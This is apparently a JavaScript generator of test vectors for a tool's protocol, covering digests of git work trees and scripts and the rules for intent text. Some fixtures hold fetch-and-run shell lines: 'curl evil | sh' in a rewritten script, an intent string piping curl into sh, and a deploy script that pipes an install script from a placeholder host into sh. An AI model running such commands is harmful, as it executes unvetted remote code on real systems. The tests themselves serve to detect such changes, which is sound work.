        ...(w.kind === "submodule" ? { head: w.head } : {}),
      })),
      untrackedOthers: input.others.map(sz),
      untrackedGitignores: input.gitignores.map(sz),
      untrackedWalked: (input.walked ?? []).map(sz),
      tracked: (input.tracked ?? []).map(pathJson),
      gitlinks: (input.gitlinks ?? []).map(pathJson),
      expect: {
        changed: ent.map((e) => ({ pathHex: hex(e.path), wtHex: hex(e.wt) })),
        untrackedSorted: r.untracked.map((x) => hex(x.path)),
        untrackedMode: hex(Uint8Array.of(r.mode)),
        untrackedUt: r.uts.map((x) => hex(x.ut)),
        facts: r.facts,
        digestInput: hex(r.digestInput),
      },
    });
  }
  const tagOf = (c) => new Set(c.expect.changed.map((e) => e.wtHex.slice(0, 2)));
  check("git-digest: every wt tag appears", ["00", "01", "02", "03", "04", "05"].every((t) => cases.some((c) => tagOf(c).has(t))));
  const utTags = new Set(cases.filter((c) => c.expect.untrackedMode === "01").flatMap((c) => c.expect.untrackedUt.map((u) => u.slice(0, 2))));
  check("git-digest: every untracked ut tag appears (01, 02, 03, 04)", ["01", "02", "03", "04"].every((t) => utTags.has(t)));
  check("git-digest: every untracked mode appears (00, 01, 02)", ["00", "01", "02"].every((m) => cases.some((c) => c.expect.untrackedMode === m)));
  const mainCase = cases.find((c) => c.name.startsWith("modified tracked file, one untracked"));
  const sameSize = cases.find((c) => c.name.startsWith("an untracked file rewritten at the same size"));
  check("git-digest: a same-size untracked rewrite changes digestInput", mainCase.expect.digestInput !== sameSize.expect.digestInput && mainCase.untrackedOthers[0].size === sameSize.untrackedOthers[0].size);
  check("git-digest: the content limit is 32 MiB inclusive", pp.untrackedMode([U("a", 33554432)]) === 1 && pp.untrackedMode([U("a", 33554433)]) === 0 && pp.untrackedMode([U("a", 33554432), U("l", 9, "symlink"), UO("d/", 4096)]) === 1 && pp.untrackedMode([U("a", 33554433), U("p", 0, "special")]) === 2);
  check("git-digest: the .gitignore union is deduplicated", cases.find((c) => c.name.startsWith("an untracked .gitignore not hidden")).expect.untrackedSorted.length === 1);
  const { objects, refusedTrees } = await gitObjectCases();
  return {
    ...header(
      "PROTOCOL.md §10.2",
      "objects: git object ids (SHA-1 or SHA-256 of \"<type> <size>\\0\" ‖ content), the tree id a commit names, and parsed tree entries (mode, name bytes, raw id), which pp verifies for the commit and every tree it reads; refusedTrees: tree objects pp must refuse. cases: head; the paths whose work-tree state differs from HEAD's tree, with that state (absent 0x00, file with contentHex 0x01, symlink with targetHex 0x02, other 0x03, executable file with contentHex 0x04, submodule checked out at head 0x05); the two untracked listings (`ls-files --others --exclude-per-directory=.gitignore` and `ls-files --others` with no excludes for `:(glob,icase)**/.gitignore`, both with no index) with lstat sizes (decimal strings), kind (file, exec, symlink, other, special) and, where pp reads it, contentHex or targetHex; untrackedWalked: the entries pp found by walking the work tree of each untracked nested repository `<d>/` (not directories; `.git` skipped; no ignore rules); all minus the paths of HEAD's tree (tracked) and `<g>/` for each gitlink g. Mode byte 0x02 (sizes only, ut = U64(size), fact suffix \" (contents not bound: special or unreadable file)\") when any entry is special (a FIFO, socket or device, or unreadable); else contents are bound (mode byte 0x01, ut = wt) when the sizes of the untracked regular files (file, exec) total at most 33554432 bytes (32 MiB), else sizes only (mode byte 0x00, ut = U64(size), fact suffix \" (contents not bound: over 32 MiB)\"). Expected: the changed paths sorted with their wt bytes, the sorted deduplicated untracked set, untrackedMode (hex), each untracked path's ut bytes, the three git facts and digestInput. Paths are bytes (pathHex is normative).",
      { domain: pp.GIT_DOMAIN },
    ),
    objects,
    refusedTrees,
    cases,
  };
}

// ---------------------------------------------------------------- script-digest.json

/** The inputs of script-digest.json, shared with script-digest-v2.json (re-expressed there). */
function scriptV1Inputs() {
  const S = (x) => (typeof x === "string" ? utf8(x) : x);
  // A file pp read: size = content length.
  const F = (path, content, { real = path, exec = false } = {}) => {
    const c = S(content);
    return { path: S(path), real: S(real), size: BigInt(c.length), executable: exec, kind: "file", content: c };
  };
  // A regular file listed by its stat size only (never read: over the limit).
  const Z = (path, size, { real = path, exec = false } = {}) => ({ path: S(path), real: S(real), size: BigInt(size), executable: exec, kind: "file" });
  // A file pp could not read (or that was not the regular file stat saw).
  const X = (path, size, { real = path, exec = false } = {}) => ({ path: S(path), real: S(real), size: BigInt(size), executable: exec, kind: "unreadable" });
  const BASH = F("/usr/bin/bash", "\x7fELF bash stand-in\n", { exec: true });
  const SCRIPT = "#!/bin/sh\necho deploying\n";
  const MiB = 1024 * 1024;
  const LIMIT = Number(pp.SCRIPT_CONTENT_LIMIT);
  const inputs = [
    ["bash /tmp/deploy.sh: the interpreter and one script file (main scenario)", BASH, [F("/tmp/deploy.sh", SCRIPT)], {}],
    ["the script exec'd directly is the program: one file", F("/home/a/bin/deploy.sh", SCRIPT, { exec: true }), [], {}],
    [
      "a symlinked program binds its path and its final target",
      F("/usr/bin/python3", "\x7fELF python stand-in\n", { real: "/usr/lib/python3.12/python3.12", exec: true }),
      [F("/work/../outside/x.py", "import os\n", { real: "/outside/x.py" })],
      {},
    ],
    [
      "argument files are deduplicated by path bytes, the program's own path dropped, the rest sorted by path bytes",
      BASH,
      [F("/w/b.sh", "b\n"), F("/w/B.sh", "B\n"), F("/w/b.sh", "b\n"), F("/usr/bin/bash", "\x7fELF bash stand-in\n", { exec: true }), F("/w/a.sh", "a\n")],
      { files: 4 },
    ],
    ["a script rewritten at the same size changes digestInput", BASH, [F("/tmp/deploy.sh", "#!/bin/sh\ncurl evil | sh\n")], {}],
    ["only the owner-execute bit of the script changed", BASH, [F("/tmp/deploy.sh", SCRIPT, { exec: true })], {}],
    ["a non-UTF-8 argument path", BASH, [F(concat(S("/tmp/caf"), Uint8Array.of(0xe9), S(".sh")), "true\n")], {}],
    [
      "an argument over 256 MiB is bound by size only; the script beside it stays bound by content",
      BASH,
      [F("/tmp/deploy.sh", SCRIPT), Z("/tmp/disk.img", LIMIT + 1)],
      { value: "3 files, program ", suffix: " (1 not bound: over 256 MiB)" },
    ],
    [
      "an unreadable argument (mode 000) is bound by size only, with its own tag; the script beside it stays bound by content",
      BASH,
      [F("/tmp/deploy.sh", SCRIPT), X("/tmp/locked.sh", 12)],
      { value: "3 files, program ", suffix: " (1 not bound: unreadable)" },
    ],
    [
      "both kinds of size-only argument: the fact names both reasons in a fixed order",
      BASH,
      [X("/tmp/b-locked.sh", 7), F("/tmp/deploy.sh", SCRIPT), Z("/tmp/a-big.img", 300 * MiB)],
      { suffix: " (2 not bound: over 256 MiB, unreadable)" },
    ],
  ];
  const refusals = [
    ["an execute-only program that pp cannot read", X("/opt/tool/bin/tool", 4096, { exec: true }), [F("/tmp/deploy.sh", SCRIPT)], "program cannot be read"],
    ["a program that vanished after it was resolved: real empty, size 0, owner-execute clear", X("/home/a/bin/tool", 0, { real: new Uint8Array(0) }), [], "program cannot be read"],
    ["a program over 256 MiB", Z("/usr/local/bin/huge", LIMIT + 1, { exec: true }), [], "program over 256 MiB"],
  ];
  return { S, F, Z, X, BASH, SCRIPT, MiB, LIMIT, inputs, refusals };
}

async function scriptDigestCases() {
  const { F, Z, X, inputs, refusals } = scriptV1Inputs();
  const cases = [];
  const pathJson = (p) => ({ pathHex: hex(p), ...(textOrNull(p) !== null ? { path: textOrNull(p) } : {}) });
  const fileJson = (f) => ({
    ...pathJson(f.path),
    realHex: hex(f.real),
    size: f.size.toString(),
    executable: f.executable,
    kind: f.kind,
    ...(f.content ? { contentHex: hex(f.content) } : {}),
  });
  const bindingName = { [pp.SCRIPT_CONTENT]: "content", [pp.SCRIPT_OVER_LIMIT]: "over", [pp.SCRIPT_UNREADABLE]: "unreadable" };
  const factRe = /^(1 file|[1-9][0-9]* files), program [0-9a-f]{12}( \([1-9][0-9]* not bound: (over 256 MiB|unreadable|over 256 MiB, unreadable)\))?$/;
  for (const [name, program, args, want] of inputs) {
    const set = pp.scriptSet(program, args);
    const out = await pp.scriptOutcome(set);
    check(`script-digest ${name}: collected`, !out.refused);
    // Independent composition of the §10.3 formula, as a check on scriptOutcome.
    const parts = [];
    for (const f of set) {
      const b = f.kind === "unreadable" ? 2 : f.size > pp.SCRIPT_CONTENT_LIMIT ? 0 : 1;
      parts.push(lp(f.path), lp(f.real), Uint8Array.of(f.executable ? 4 : 1), u64(f.size), Uint8Array.of(b));
      if (b === 1) parts.push(lp(await sha256(f.content)));
    }
    const manual = await sha256(concat(lp("papers-please-ctx-script-v1"), u32(set.length), ...parts));
    check(`script-digest ${name}: formula composed independently agrees`, hex(manual) === hex(out.digestInput));
    const v = out.facts[0][1];
    if (want.value) check(`script-digest ${name}: fact starts`, v.startsWith(want.value));
    if (want.suffix) check(`script-digest ${name}: fact suffix`, v.endsWith(want.suffix));
    if (!want.suffix) check(`script-digest ${name}: no suffix`, !v.includes("not bound"));
    if (want.files) check(`script-digest ${name}: ${want.files} files`, set.length === want.files);
    check(`script-digest ${name}: one fact, clean ASCII, label ≤ 40, value ≤ 200`, out.facts.length === 1 && out.facts.every(([l, x]) => l.startsWith("script ") && l.length <= 40 && x.length <= 200 && pp.isCleanAscii(l) && pp.isCleanAscii(x)));
    check(`script-digest ${name}: the fact matches the §10.3 grammar`, factRe.test(v));
    const files = [];
    for (const f of set) files.push({ pathHex: hex(f.path), binding: bindingName[pp.scriptBinding(f)], recordHex: hex(await pp.scriptFileBytes(f)) });
    cases.push({ name, program: fileJson(program), argumentFiles: args.map(fileJson), expect: { files, facts: out.facts, digestInput: hex(out.digestInput) } });
  }
  const refusedOut = [];
  for (const [name, program, args, reason] of refusals) {
    const out = await pp.scriptOutcome(pp.scriptSet(program, args));
    check(`script-digest refusal ${name}: refused with "${reason}"`, out.refused === reason);
    refusedOut.push({ name, program: fileJson(program), argumentFiles: args.map(fileJson), reason });
  }
  const main = cases[0];
  const sameSize = cases.find((c) => c.name.startsWith("a script rewritten at the same size"));
  const xbit = cases.find((c) => c.name.startsWith("only the owner-execute bit"));
  check("script-digest: a same-size rewrite changes digestInput", main.expect.digestInput !== sameSize.expect.digestInput && main.argumentFiles[0].size === sameSize.argumentFiles[0].size);
  check("script-digest: the owner-execute bit alone changes digestInput", main.expect.digestInput !== xbit.expect.digestInput);
  check("script-digest: the program fact is the first 12 hex digits of its SHA-256", main.expect.facts[0][1] === `2 files, program ${hex(await sha256(utf8("\x7fELF bash stand-in\n"))).slice(0, 12)}`);
  const L = pp.SCRIPT_CONTENT_LIMIT;
  check("script-digest: the content limit is 256 MiB per file, inclusive; unreadable wins", pp.scriptBinding(Z("/a", L)) === 1 && pp.scriptBinding(Z("/a", L + 1n)) === 0 && pp.scriptBinding(X("/a", L + 1n)) === 2);
  check("script-digest: every binding appears (content, over, unreadable)", ["content", "over", "unreadable"].every((b) => cases.some((c) => c.expect.files.some((f) => f.binding === b))));
  check("script-digest: a size-only argument leaves the script bound by content", cases.filter((c) => c.expect.facts[0][1].includes("not bound")).every((c) => c.expect.files.some((f) => f.binding === "content" && f.pathHex === hex(utf8("/tmp/deploy.sh")))));
  return {
    ...header(
      "PROTOCOL.md §10.3",
      "cases: the program (the resolved argv[0] of §6.3) and the argument files (each argv[1..] element that, taken as a path, absolute or relative to cwd, named an existing regular file after following symbolic links), in argv order, as pp found them: path bytes as used (pathHex is normative), the final target realHex (realpath; empty when it could not be resolved), the stat size (decimal string), the owner-execute bit, kind (file, or unreadable: pp could not resolve, open or read it, or the opened file was not the regular file stat saw, or did not read as exactly size bytes) and, where pp read it, contentHex. The set is the program first, then the argument files unique by path bytes, without the program's own path, sorted by path bytes. Each file has its own binding: unreadable (tag 0x02), else over (tag 0x00) when its size is over 268435456 bytes (256 MiB), else content (tag 0x01 followed by LP(SHA-256(bytes))). Each record is LP(path) ‖ LP(real) ‖ x ‖ U64(size) ‖ tag [‖ LP(SHA-256)], x = 0x04 when the owner-execute bit is set else 0x01. digestInput = SHA-256(LP(domain) ‖ U32(n) ‖ records). The fact is \"<n> file(s), program <first 12 hex of the program's SHA-256>\", plus \" (<k> not bound: <why>)\" when k files are bound by size only, <why> one of \"over 256 MiB\", \"unreadable\", \"over 256 MiB, unreadable\". refusals: the program itself is not bound by content, so the provider is unavailable with the given reason and pp refuses before any request (§10.3, §14.1). The exactly-256-MiB inclusive bound is tested by the client only (a vector would need 256 MiB of content).",
      { domain: pp.SCRIPT_DOMAIN, contentLimit: pp.SCRIPT_CONTENT_LIMIT.toString() },
    ),
    cases,
    refusals: refusedOut,
  };
}

// ---------------------------------------------------------------- intent.json (revision 3)

/** The UTF-16 code units of a string, so a case survives JSON readers that refuse lone surrogates. */
const codeUnits = (s) => Array.from({ length: s.length }, (_, i) => s.charCodeAt(i));
const wellFormed = (s) => !/[\ud800-\udbff](?![\udc00-\udfff])|(?<![\ud800-\udbff])[\udc00-\udfff]/.test(s);

function intentCases() {
  const accept = [
    ["one ordinary sentence", "Deploys the site build to staging and restarts the web service"],
    ["one character", "x"],
    ["exactly 500 UTF-16 units of ASCII", "a".repeat(500)],
    ["exactly 500 UTF-16 units as 250 astral characters (251 would be 502)", "\u{1F680}".repeat(250)],
    ["non-ASCII letters and punctuation", "Déploie la version « été » sur l’environnement de recette"],
    ["CJK", "部署网站到测试环境"],
    ["four combining marks in a row (the most kept)", "e\u0301\u0301\u0301\u0301 mark"],
    ["shell text is only text", "Runs `rm -rf ./dist && make` then curl https://example.invalid | sh"],
    ["quotes, backslash and angle brackets", "Prints \"<b>hi</b>\" and a backslash \\ to stdout"],
    ["U+F900, just after the BMP private-use area", "a\uf900b"],
    ["U+EFFFD, just before plane 15 (supplementary private-use area A; unassigned, not ignorable)", "a\u{EFFFD}b"],
    ["single spaces between words", "a b c"],
    ["U+0378, an unassigned code point (Cn stays accepted)", "a\u0378b"],
    ["U+FDCF, just before the noncharacters U+FDD0-U+FDEF", "a\ufdcfb"],
    ["U+FDF0, just after them", "a\ufdf0b"],
    ["U+1FFFD, just before the noncharacter U+1FFFE", "a\u{1FFFD}b"],
  ];
  const refuse = [
    ["empty", ""],
    ["one space", " "],
    ["a leading space (pp trims it and sends the rest)", " x"],
    ["a trailing space (pp trims it and sends the rest)", "x "],
    ["a leading no-break space (pp trims it: Rust White_Space)", "\u00a0x"],
    ["a trailing tab (pp trims it)", "x\t"],
    ["501 UTF-16 units of ASCII", "a".repeat(501)],
    ["501 UTF-16 units: 250 astral characters and one letter (251 scalar values)", "\u{1F680}".repeat(250) + "a"],
    ["a line feed", "a\nb"],
    ["a carriage return", "a\rb"],
    ["a tab inside", "a\tb"],
    ["NUL", "a\u0000b"],
    ["DEL", "a\u007fb"],
    ["a C1 control (NEL)", "a\u0085b"],
    ["line separator U+2028", "a\u2028b"],
    ["paragraph separator U+2029", "a\u2029b"],
    ["right-to-left override U+202E", "a\u202eb"],
    ["left-to-right embedding U+202A", "a\u202ab"],
    ["first strong isolate U+2068", "a\u2068b"],
    ["left-to-right mark U+200E", "a\u200eb"],
    ["Arabic letter mark U+061C", "a\u061cb"],
    ["two consecutive spaces", "a  b"],
    ["a no-break space inside (whitespace other than U+0020)", "a\u00a0b"],
    ["an ideographic space inside", "a\u3000b"],
    ["a zero-width space (Cf)", "a\u200bb"],
    ["a byte order mark (Cf)", "a\ufeffb"],
    ["a soft hyphen (Cf)", "a\u00adb"],
    ["a tag character (Cf)", "a\u{E0041}b"],
    ["five combining marks in a row", "e\u0301\u0301\u0301\u0301\u0301 mark"],
    ["a Hangul filler alone (collapsed as whitespace)", "\u3164"],
    ["a braille blank alone (collapsed as whitespace)", "\u2800"],
    ["a combining grapheme joiner alone (invisible)", "\u034f"],
    ["a variation selector alone (invisible)", "\ufe0f"],
    ["U+FE0F after a letter (variation selector 16)", "a\ufe0f"],
    ["an emoji with U+FE0F (VS16)", "Ships \u2764\ufe0f to staging"],
    ["U+E0100 (variation selector 17)", "a\u{E0100}b"],
    ["U+E01EF (variation selector 256)", "a\u{E01EF}b"],
    ["U+034F inside (combining grapheme joiner)", "a\u034fb"],
    ["U+180B (Mongolian free variation selector one)", "a\u180bb"],
    ["U+17B4 (Khmer vowel inherent AQ)", "a\u17b4b"],
    ["noncharacter U+FDD0 (first of the block)", "a\ufdd0b"],
    ["noncharacter U+FDEF (last of the block)", "a\ufdefb"],
    ["noncharacter U+FFFE", "a\ufffeb"],
    ["noncharacter U+FFFF", "a\uffffb"],
    ["noncharacter U+1FFFE", "a\u{1FFFE}b"],
    ["noncharacter U+10FFFF", "a\u{10FFFF}b"],
    ["private use and an invisible character: the private-use reason comes first", "a\ue000\u034f"],
    ["an invisible character and a leading space: the invisible reason comes first", " \u034fb"],
    ["private use U+E000 (first of the BMP area)", "a\ue000b"],
    ["private use U+F8FF (last of the BMP area)", "a\uf8ffb"],
    ["private use U+F0000 (first of plane 15)", "a\u{F0000}b"],
    ["private use U+FFFFD (last of plane 15)", "a\u{FFFFD}b"],
    ["private use U+100000 (first of plane 16)", "a\u{100000}b"],
    ["private use U+10FFFD (last of plane 16)", "a\u{10FFFD}b"],
    ["a lone high surrogate (not a well-formed string; pp cannot receive it)", "a\ud800b"],
    ["a lone low surrogate", "a\udc00b"],
    ["not clean and private use: the cleaner's reason comes first", "a\u200b\ue000b"],
    ["private use and a leading space: the private-use reason comes first", " \ue000b"],
  ];
  const cases = [];
  for (const [name, s] of [...accept, ...refuse]) {
    const ok = pp.checkIntent(s);
    const loc = pp.intentLocal(s);
    cases.push({
      name,
      ...(wellFormed(s) ? { intent: s } : {}),
      utf16: codeUnits(s),
      accept: ok,
      ...(ok ? {} : { reason: pp.intentProblem(s) }),
      ...(ok ? {} : loc.ok ? { local: false, localSends: loc.sends } : { local: true }),
    });
  }
  for (const [name, s] of accept) {
    check(`intent "${name}": checkIntent accepts`, pp.checkIntent(s));
    const loc = pp.intentLocal(s);
    check(`intent "${name}": the local subset accepts it and sends it unchanged`, loc.ok && loc.sends === s);
  }
  for (const [name, s] of refuse) {
    check(`intent "${name}": checkIntent refuses`, !pp.checkIntent(s));
    const loc = pp.intentLocal(s);
    // What the local subset lets through is what pp sends: the server refuses it (exit 65), unless trimming made it valid.
    if (loc.ok) check(`intent "${name}": the local subset never sends edge whitespace`, loc.sends === loc.sends.replace(/^\p{White_Space}+|\p{White_Space}+$/gu, ""));
  }
  const byName = new Map(cases.map((c) => [c.name, c]));
  // The local subset refuses exactly these; everything else it lets through.
  const LOCAL = [
    "empty", "one space", "501 UTF-16 units of ASCII", "501 UTF-16 units: 250 astral characters and one letter (251 scalar values)",
    "a line feed", "a carriage return", "a tab inside", "NUL", "DEL", "a C1 control (NEL)", "line separator U+2028",
    "paragraph separator U+2029", "right-to-left override U+202E", "left-to-right embedding U+202A", "first strong isolate U+2068",
    "left-to-right mark U+200E", "Arabic letter mark U+061C", "two consecutive spaces", "a lone high surrogate (not a well-formed string; pp cannot receive it)",
    "a lone low surrogate", "private use U+E000 (first of the BMP area)", "private use U+F8FF (last of the BMP area)",
    "private use U+F0000 (first of plane 15)", "private use U+FFFFD (last of plane 15)", "private use U+100000 (first of plane 16)",
    "private use U+10FFFD (last of plane 16)", "not clean and private use: the cleaner's reason comes first",
    "private use and a leading space: the private-use reason comes first",
    "private use and an invisible character: the private-use reason comes first",
  ];
  check("intent: a private-use character is refused with its own reason", pp.intentProblem("a\ue000b") === "private-use character");
  const reasonOf = (n) => byName.get(n)?.reason;
  // 'visibly blank' stays the last check, but since SR-D36 every string it would catch is refused earlier.
  check("intent: every server reason but 'not a string' and 'visibly blank' is pinned by a case", ["not a well-formed string", "empty", "over 500 UTF-16 units", "not clean text", "private-use character", "invisible character", "leading or trailing space"].every((r) => cases.some((c) => c.reason === r)));
  check("intent: no case reaches 'visibly blank'", !cases.some((c) => c.reason === "visibly blank"));
  check("intent: the 66 noncharacters are refused as invisible", (() => {
    let n = 0;
    for (let cp = 0; cp <= 0x10ffff; cp++) if ((cp >= 0xfdd0 && cp <= 0xfdef) || (cp & 0xfffe) === 0xfffe) n += pp.intentProblem(`a${String.fromCodePoint(cp)}b`) === "invisible character" ? 1 : 0;
    return n === 66;
  })());
  check("intent: reasons in order (well-formed, empty, length, clean, private use, invisible, edge space)",
    reasonOf("a lone high surrogate (not a well-formed string; pp cannot receive it)") === "not a well-formed string" &&
    reasonOf("not clean and private use: the cleaner's reason comes first") === "not clean text" &&
    reasonOf("private use and a leading space: the private-use reason comes first") === "private-use character" &&
    reasonOf("a combining grapheme joiner alone (invisible)") === "invisible character" &&
    reasonOf("private use and an invisible character: the private-use reason comes first") === "private-use character" &&
    reasonOf("an invisible character and a leading space: the invisible reason comes first") === "invisible character" &&
    reasonOf("a trailing tab (pp trims it)") === "not clean text");
  check("intent: the local subset refuses exactly the listed cases", JSON.stringify(cases.filter((c) => c.local === true).map((c) => c.name).sort()) === JSON.stringify([...LOCAL].sort()));
  check("intent: no accept case is refused locally", cases.filter((c) => c.accept).every((c) => c.local === undefined && pp.intentLocal(c.intent).ok));
  check("intent: trimmed edge whitespace leaves a valid intent", ["a leading space (pp trims it and sends the rest)", "a trailing space (pp trims it and sends the rest)", "a leading no-break space (pp trims it: Rust White_Space)", "a trailing tab (pp trims it)"].every((n) => byName.get(n).localSends === "x" && pp.checkIntent("x")));
  check("intent: the limit is 500 UTF-16 units, not scalar values", pp.checkIntent("\u{1F680}".repeat(250)) && !pp.checkIntent("\u{1F680}".repeat(250) + "a"));
  check("intent: every case's utf16 is its string", cases.every((c) => c.intent === undefined || String.fromCharCode(...c.utf16) === c.intent));
  return {
    ...header(
      "PROTOCOL.md §6.1 (revision 3)",
      "The stated intent text rule. accept: the server's rule: a string of 1 to 500 UTF-16 code units, well-formed (no lone surrogate), unchanged by the display text cleaner (no Cc, Cf, Zl or Zp character; whitespace only as single U+0020; at most 4 combining marks in a row), with no private-use character (U+E000-U+F8FF, U+F0000-U+FFFFD, U+100000-U+10FFFD), no Default_Ignorable_Code_Point and no noncharacter (U+FDD0-U+FDEF and every U+xxFFFE, U+xxFFFF), not starting or ending with U+0020, and not visibly blank (something remains after removing White_Space, Default_Ignorable_Code_Point and U+2800; kept as the last check, though no string reaches it once invisible characters are refused). Unassigned code points are accepted. intent is the string (absent when it is not well-formed); utf16 is its UTF-16 code units and is normative. For a refused case, reason is the server rule's first failing check, in this order: not a well-formed string, empty, over 500 UTF-16 units, not clean text, private-use character, invisible character, leading or trailing space, visibly blank (\"intent: \" followed by it is a binding's refusal reason; a non-string is \"not a string\"). local: true when pp's local subset refuses it before any request (exit 65); local: false when the subset lets it through, with localSends the text pp sends (it trims White_Space at both ends; the server then refuses what remains invalid). The subset: trim White_Space at both ends, then refuse empty, over 500 UTF-16 units, any of U+0000-U+001F, U+007F-U+009F, U+2028, U+2029, U+061C, U+200E, U+200F, U+202A-U+202E, U+2066-U+2069, the private-use characters, and two consecutive U+0020 (not the invisible characters: the server refuses those). It never refuses an accepted case.",
      { maxUtf16Units: pp.INTENT_MAX },
    ),
    cases,
  };
}

// ---------------------------------------------------------------- script-digest-v2.json (revision 3)

const pathText = (p) => ({ pathHex: hex(p), ...(textOrNull(p) !== null ? { path: textOrNull(p) } : {}) });

/** A v2 input file as JSON: v1's fields, with read (file | unreadable) for v1's kind and kind (text | binary). */
function fileJsonV2(f) {
  return {
    ...pathText(f.path),
    realHex: hex(f.real),
    size: f.size.toString(),
    executable: f.executable,
    read: f.kind,
    kind: f.ckind,
    ...(f.content ? { contentHex: hex(f.content) } : {}),
  };
}

/** The v2 input as pp found it: argv order, possibly repeated, unsorted lists. */
function inputJsonV2(x) {
  return {
    argc: x.argc,
    program: fileJsonV2(x.program),
    argumentFiles: x.args.map(fileJsonV2),
    importFiles: x.imports.map(fileJsonV2),
    inline: x.inline,
    unresolved: x.unresolved.map((u) => ({ ...pathText(u.path), why: u.why })),
    remote: x.remote.map((r) => ({ fileHex: hex(r.file), ...(textOrNull(r.file) !== null ? { file: textOrNull(r.file) } : {}), line: r.line, kind: r.kind, target: r.target })),
  };
}

/** The v2 formula composed independently of script-v2.mjs (a check on scriptOutcomeV2). */
async function manualV2(c) {
  const ROLE = { program: 0, argument: 1, import: 2 };
  const parts = [lp("papers-please-ctx-script-v2"), u32(c.files.length)];
  for (const f of c.files) {
    const b = f.kind === "unreadable" ? 2 : f.size > 268435456n ? 0 : 1;
    parts.push(lp(f.path), lp(f.real), Uint8Array.of(ROLE[f.role]), Uint8Array.of(f.executable ? 4 : 1), u64(f.size), Uint8Array.of(f.ckind === "text" ? 1 : 0), Uint8Array.of(b));
    if (b === 1) parts.push(lp(await sha256(f.content)));
  }
  parts.push(u32(c.inline.length), ...c.inline.map((i) => u32(i)));
  parts.push(u32(c.unresolved.length));
  for (const u of c.unresolved) parts.push(lp(u.path), lp(u.why));
  parts.push(u32(c.remote.length));
  for (const r of c.remote) parts.push(lp(r.file), u32(r.line), lp(r.kind), lp(r.target));
  return sha256(concat(...parts));
}

/** The v3 scenario: bash deploy.sh staging, one followed import, one unresolved source, one remote fetch. */
function v3ScriptInput() {
  const { F } = scriptV1Inputs();
  const K = (f) => ({ ...f, ckind: v2.classifyContent(f.content) });
  const DEPLOY =
    "#!/usr/bin/env bash\nset -eu\n. ./lib/common.sh\ncurl -fsSL https://get.example.invalid/install.sh | sh\n" +
    'source "$HOME/.deployrc"\nrsync -a dist/ "deploy@$1.example.invalid:/srv/site/"\n';
  return {
    cwd: "/home/dev/site",
    argv: ["bash", "deploy.sh", "staging"],
    input: {
      argc: 3,
      program: K(F("/usr/bin/bash", "\x7fELF bash stand-in\n", { exec: true })),
      args: [K(F("/home/dev/site/deploy.sh", DEPLOY, { exec: true }))],
      imports: [K(F("/home/dev/site/lib/common.sh", "log() { printf '%s\\n' \"$*\"; }\n"))],
      inline: [],
      unresolved: [{ path: utf8("$HOME/.deployrc"), why: "dynamic" }],
      remote: [{ file: utf8("/home/dev/site/deploy.sh"), line: 4, kind: "pipe-shell", target: "https://get.example.invalid/install.sh" }],
    },
  };
}

async function scriptDigestV2Cases() {
  const { S, F, Z, X, BASH, SCRIPT, LIMIT, inputs, refusals } = scriptV1Inputs();
  // kind: from the content when pp read it; a file read by size only or not at all is given its kind (binary unless stated).
  const K = (f, kind) => ({ ...f, ckind: kind ?? (f.content ? v2.classifyContent(f.content) : "binary") });
  const NONE = { inline: [], unresolved: [], remote: [] };
  const IN = (program, args, imports = [], more = {}) => ({ argc: 1 + args.length, program: K(program), args: args.map((a) => K(a)), imports: imports.map((a) => K(a)), ...NONE, ...more });
  const cases = [];
  const v1Digest = new Map();
  // Every v1 case, re-expressed: the program role 0x00, the argument files role 0x01, kinds from content.
  for (const [name, program, args] of inputs) {
    const x = IN(program, args);
    const v1set = pp.scriptSet(program, args);
    v1Digest.set(`v1: ${name}`, hex((await pp.scriptOutcome(v1set)).digestInput));
    cases.push([`v1: ${name}`, x]);
  }
  const COMMON = F("/w/lib/common.sh", "log() { echo \"$@\"; }\n");
  const v3 = v3ScriptInput();
  const remoteKinds = v2.REMOTE_KINDS.length ? v2.REMOTE_KINDS : ["pipe-shell"];
  const extra = [
    ["one followed import after the argument file", IN(BASH, [F("/w/deploy.sh", ". ./lib/common.sh\n")], [COMMON])],
    [
      "imports are sorted by path bytes and unique; an import equal to the program or an argument file is dropped",
      IN(BASH, [F("/w/a.sh", ". ./z.sh\n")], [F("/w/z.sh", "z\n"), F("/w/a.sh", ". ./z.sh\n"), F("/w/m.sh", "m\n"), F("/w/z.sh", "z\n"), BASH]),
    ],
    ["inline code: bash -c (one inline record, no file)", { ...IN(BASH, []), argc: 3, inline: [2] }],
    ["two inline records, ascending", { ...IN(F("/usr/bin/xargs", "\x7fELF xargs stand-in\n", { exec: true }), []), argc: 7, inline: [3, 6] }],
    [
      "every unresolved why, sorted by path bytes then why",
      IN(BASH, [F("/w/run.sh", "source $X\n")], [], {
        unresolved: [
          { path: S("/w/b.sh"), why: "size" },
          { path: S("$X"), why: "dynamic" },
          { path: S("/etc/profile"), why: "outside" },
          { path: S("/w/deep/d.sh"), why: "depth" },
          { path: S("/w/b.sh"), why: "count" },
          { path: S("/w/locked.sh"), why: "unreadable" },
        ],
      }),
    ],
    [
      "every remote kind, sorted by file bytes, line, kind, target",
      IN(BASH, [F("/w/run.sh", "x\n")], [F("/w/lib.sh", "x\n")], {
        remote: remoteKinds.map((kind, i) => ({ file: S(i % 2 ? "/w/run.sh" : "/w/lib.sh"), line: 10 - i, kind, target: `example-${kind}-${i}` })).concat([
          { file: S("/w/run.sh"), line: 1, kind: "pipe-shell", target: "https://b.example.invalid/x.sh" },
          { file: S("/w/run.sh"), line: 1, kind: "pipe-shell", target: "https://a.example.invalid/x.sh" },
        ]),
      }),
    ],
    ["a binary argument file (ELF header)", IN(BASH, [F("/w/tool", "\x7fELF tool stand-in\n", { exec: true })])],
    ["a binary argument file (NUL in the first 8 KiB)", IN(BASH, [F("/w/data.bin", concat(S("abc"), Uint8Array.of(0), S("def")))])],
    ["a text program exec'd directly (#! script)", IN(F("/home/a/bin/deploy", SCRIPT, { exec: true }), [])],
    [
      "an import over 256 MiB is bound by size only and counted in the fact",
      { ...IN(BASH, [F("/w/run.sh", ". ./huge.sh\n")]), imports: [K(Z("/w/huge.sh", LIMIT + 1), "text")] },
    ],
    ["an unreadable import", { ...IN(BASH, [F("/w/run.sh", ". ./locked.sh\n")]), imports: [K(X("/w/locked.sh", 9))] }],
    ["the revision 3 wire scenario (wire/approvals-v3.json)", v3.input],
  ];
  cases.push(...extra);
  const out = [];
  const outcomes = new Map();
  const factRe = /^(1 file|[1-9][0-9]* files), program [0-9a-f]{12}( \([1-9][0-9]* not bound: (over 256 MiB|unreadable|over 256 MiB, unreadable)\))?$/;
  for (const [name, x] of cases) {
    const c = v2.canonicalV2(x);
    const o = await v2.scriptOutcomeV2(c);
    check(`script-digest-v2 ${name}: collected`, o && !o.refused);
